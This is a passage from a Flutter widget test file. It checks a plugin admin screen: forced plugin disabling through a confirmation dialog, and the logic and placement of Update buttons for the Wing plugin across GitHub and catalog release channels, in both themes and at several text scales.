          matching: find.textContaining('Platform adapters restarted: telegram.'),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: receiptCard,
          matching: find.textContaining('Dashboard APIs reloaded: meshy.'),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: receiptCard,
          matching: find.textContaining(
            'Dashboard API failed to reload (legacy-api); the previous version keeps serving.',
          ),
        ),
        findsOneWidget,
      );

      // 2. Toggle OFF hits remote-profile refusal -> opens adminConfirmAction dialog.
      await tester.tap(find.byType(Switch).first);
      await tester.pumpAndSettle();
      expect(find.text('Disable meshy anyway?'), findsOneWidget);
      expect(
        find.descendant(
          of: find.byType(StudioDialog),
          matching: find.textContaining('cloud-bot'),
        ),
        findsOneWidget,
      );

      // Canceling leaves plugin enabled without sending force: true.
      await tester.tap(find.byTooltip('Cancel'));
      await tester.pumpAndSettle();
      expect(toggleCalls, hasLength(1));
      expect(toggleCalls.single['force'], isNull);
      expect(session.state.pluginByKey('meshy')!.enabled, isTrue);

      // Confirming keeps dialog open with busy state while forced disable runs.
      forceDisableGate = Completer<void>();
      await tester.tap(find.byType(Switch).first);
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Disable anyway'));
      await tester.pump();
      expect(find.text('Disable meshy anyway?'), findsOneWidget);
      expect(find.bySemanticsLabel('Disabling meshy'), findsOneWidget);

      forceDisableGate.complete();
      forceDisableGate = null;
      await tester.pumpAndSettle();
      expect(find.text('Disable meshy anyway?'), findsNothing);
      expect(toggleCalls.last['force'], isTrue);
      expect(session.state.pluginByKey('meshy')!.enabled, isFalse);

      await tester.pump(pluginUpdateConfirmationDuration);
      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      session.dispose();
      fixture.http.server.close();
    },
  );

  test(
    'ProfilePlugin update-availability policy compares active Wing channel release versions and preserves non-Wing updateAvailable',
    () {
      ProfilePlugin wingPlugin({
        required String version,
        String? catalogName,
        String? pinnedSha,
        bool? updateAvailable,
      }) => ProfilePlugin(
        key: 'wing',
        name: 'wing',
        source: 'user',
        description: 'Wing companion plugin',
        status: ProfilePluginStatus.enabled,
        version: version,
        installedSha: '1809c42000000000000000000000000000000000',
        catalogVersion: null,
        catalogSha: null,
        updateAvailable: updateAvailable,
        updateTarget: null,
        pinnedSha: pinnedSha,
        catalogName: catalogName,
      );

      // GitHub main behind latest release even when Hermes updateAvailable is false.
      final githubBehind = wingPlugin(version: '0.7.1', updateAvailable: false);
      expect(
        githubBehind.hasActiveChannelUpdate(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isTrue,
      );
      expect(
        githubBehind.availableUpdateTarget(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        'v0.7.2',
      );

      // GitHub main current or ahead of release tag.
      final githubCurrent = wingPlugin(version: '0.7.2', updateAvailable: false);
      expect(
        githubCurrent.hasActiveChannelUpdate(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isFalse,
      );
      expect(
        githubCurrent.availableUpdateTarget(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isNull,
      );
      final githubAhead = wingPlugin(version: '0.7.3', updateAvailable: false);
      expect(
        githubAhead.hasActiveChannelUpdate(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isFalse,
      );

      // Counterexample: Official catalog current at v0.5.0 must NOT prompt for GitHub v0.7.2.
      final catalogCurrent = wingPlugin(
        version: '0.5.0',
        catalogName: 'wing',
        updateAvailable: false,
      );
      expect(
        catalogCurrent.hasActiveChannelUpdate(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isFalse,
      );

      // Official catalog behind catalog bump (v0.5.0 -> v0.6.0).
      expect(
        catalogCurrent.hasActiveChannelUpdate(
          catalogVersion: '0.6.0',
          githubVersion: '0.7.2',
        ),
        isTrue,
      );
      expect(
        catalogCurrent.availableUpdateTarget(
          catalogVersion: '0.6.0',
          githubVersion: '0.7.2',
        ),
        'v0.6.0',
      );

      // Pinned Wing never reports an active tracked-channel update.
      final pinned = wingPlugin(
        version: '0.6.0',
        pinnedSha: 'abcdef1234567890abcdef1234567890abcdef12',
        updateAvailable: false,
      );
      expect(
        pinned.hasActiveChannelUpdate(
          catalogVersion: '0.5.0',
          githubVersion: '0.7.2',
        ),
        isFalse,
      );
    },
  );

  testWidgets(
    'AdminPluginDetailPage moves Update button out of AppBar into the active channel or update row with accent styling in both themes and text scales',
    (tester) async {
      final fixture = _FullPluginsFixture();
      addTearDown(fixture.http.server.close);
      var latestGithubVersion = '0.7.2';
      fixture.installed
        ..clear()
        ..add({
          'key': 'wing',
          'name': 'wing',
          'source': 'user',
          'description': 'Wing Companion for the Wing Android app.',
          'status': 'enabled',
          'version': '0.7.1',
          'installed_sha': '1809c42000000000000000000000000000000000',
          'update_available': false,
        });
      fixture.catalogEntries = [
        {
          'name': 'wing',
          'title': 'Wing Companion',
          'description': 'Wing Companion for the Wing Android app.',
          'tier': 'official',
          'version': '0.5.0',
          'sha': 'cat0500000000000000000000000000000000000',
          'repo': 'https://github.com/tarkilhk/wing-hermes-plugin',
        },
      ];

      final session = ProfilePluginsSession(
        fixture.http.server.profile('alfred'),
        readWingRelease: ({bool forceRefresh = false}) async =>
            WingPluginRelease(
              WingPluginVersion.parse(latestGithubVersion)!,
              '9999999000000000000000000000000000000000',
            ),
      );
      addTearDown(session.dispose);
      await session.refresh();

      final capturePreview =
          Platform.environment['WING_CAPTURE_PLUGIN_UPDATE'] == '1';
      const previewBoundaryKey = ValueKey('plugin-inline-update-preview');
      if (capturePreview) {
        await tester.runAsync(() async {
          for (final (family, path) in const [
            ('Roboto', 'build/studio-roboto.ttf'),
            ('MaterialIcons', 'build/studio-icons.otf'),
            ('monospace', 'build/studio-mono.ttf'),
          ]) {
            final file = File(path);
            if (file.existsSync()) {
              await (FontLoader(family)..addFont(
                    file.readAsBytes().then((b) => b.buffer.asByteData()),
                  ))
                  .load();
            }
          }
        });
      }

      Future<void> snapPreview(String name) async {
        if (!capturePreview) return;
        final boundary = tester.renderObject<RenderRepaintBoundary>(
          find.byKey(previewBoundaryKey),
        );
        await tester.runAsync(() async {
          final image = await boundary.toImage(pixelRatio: 2);
          try {
            final bytes = await image.toByteData(
              format: ui.ImageByteFormat.png,
            );
            final out = File(
              'build/design-previews/plugin-inline-update/$name.png',
            );
            await out.parent.create(recursive: true);
            await out.writeAsBytes(bytes!.buffer.asUint8List());
          } finally {
            image.dispose();
          }
        });
      }

      for (final (brightness, size, textScale) in [
        (Brightness.dark, const Size(390, 844), 1.0),
        (Brightness.light, const Size(390, 844), 1.0),
        (Brightness.dark, const Size(320, 740), 2.0),
        (Brightness.light, const Size(320, 740), 2.0),
      ]) {
        tester.view.physicalSize = size;
        tester.view.devicePixelRatio = 1;
        addTearDown(tester.view.reset);

        await tester.pumpWidget(
          RepaintBoundary(
            key: previewBoundaryKey,
            child: MaterialApp(
              debugShowCheckedModeBanner: false,
              theme: wingTheme(brightness),
              home: MediaQuery(
                data: MediaQueryData(
                  size: size,
                  textScaler: TextScaler.linear(textScale),
                ),
                child: AdminPluginDetailPage(
                  session: session,
                  pluginKey: 'wing',
                  openCardsChat: (_) {},
                ),
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();
        if (textScale > 1.0) {
          await tester.ensureVisible(
            find.byKey(const ValueKey('wing-channel-github')),
          );
          await tester.pumpAndSettle();
        }
        await snapPreview(
          'wing-github-update-${brightness.name}-${textScale.toStringAsFixed(0)}x',
        );

        // Update button moved OUT of AppBar and INTO the active GitHub main row.
        expect(
          find.descendant(
            of: find.byType(AppBar),
            matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
          ),
          findsNothing,
        );
        expect(
          find.descendant(
            of: find.byType(AppBar),
            matching: find.byKey(const ValueKey('plugin-detail-remove-action')),
          ),
          findsOneWidget,
        );
        final inlineAction = find.descendant(
          of: find.byKey(const ValueKey('wing-channel-github')),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        );
        expect(inlineAction, findsOneWidget);
        expect(
          find.byKey(const ValueKey('plugin-detail-update-row')),
          findsNothing,
        );
        expect(find.byTooltip('Update plugin to v0.7.2'), findsOneWidget);

        // Button uses solid Studio accent fill and meets 48x48 touch target.
        final filled = tester.widget<FilledButton>(
          find.descendant(
            of: inlineAction,
            matching: find.byType(FilledButton),
          ),
        );
        final tokens = wingTheme(brightness).extension<WingTokens>()!;
        expect(
          filled.style?.backgroundColor?.resolve(<WidgetState>{}),
          tokens.accent,
        );
        final rect = tester.getRect(inlineAction);
        expect(rect.width, greaterThanOrEqualTo(48));
        expect(rect.height, greaterThanOrEqualTo(48));
        expect(tester.takeException(), isNull);
      }

      // When installed version catches up to v0.7.2, button moves back to AppBar.
      fixture.installed.single['version'] = '0.7.2';
      await session.refresh();
      await tester.pumpAndSettle();
      expect(
        find.descendant(
          of: find.byType(AppBar),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-github')),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsNothing,
      );

      // Official catalog channel with catalog bump moves Update button onto catalog row only.
      fixture.installed.single
        ..['version'] = '0.5.0'
        ..['catalog_name'] = 'wing';
      fixture.catalogEntries.single['version'] = '0.6.0';
      await session.refresh();
      await session.loadCatalog(forceRefresh: true);
      await tester.pumpAndSettle();
      expect(
        find.descendant(
          of: find.byType(AppBar),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsNothing,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-catalog')),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-github')),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsNothing,
      );
      expect(find.byTooltip('Update plugin to v0.6.0'), findsOneWidget);

      // Non-Wing plugin with updateAvailable moves accent Update button into plugin-detail-update-row.
      fixture.installed.add({
        'key': 'meshy',
        'name': 'meshy',
        'source': 'user',
        'description': '3D asset generator',
        'status': 'enabled',
        'version': '1.0.0',
        'catalog_name': 'meshy',
        'catalog_version': '1.2.0',
        'update_available': true,
      });
      await session.refresh();
      tester.view.physicalSize = const Size(390, 844);
      await tester.pumpWidget(
        RepaintBoundary(
          key: previewBoundaryKey,
          child: MaterialApp(
            debugShowCheckedModeBanner: false,
            theme: wingTheme(Brightness.dark),
            home: AdminPluginDetailPage(session: session, pluginKey: 'meshy'),
          ),
        ),
      );
      await tester.pumpAndSettle();
      await snapPreview('meshy-update-dark-1x');
      expect(
        find.descendant(
          of: find.byType(AppBar),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsNothing,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('plugin-detail-update-row')),
          matching: find.byKey(const ValueKey('plugin-detail-deploy-action')),
        ),
        findsOneWidget,
      );
      expect(find.byTooltip('Update plugin to 1.2.0'), findsOneWidget);
      expect(tester.takeException(), isNull);
    },
  );
}
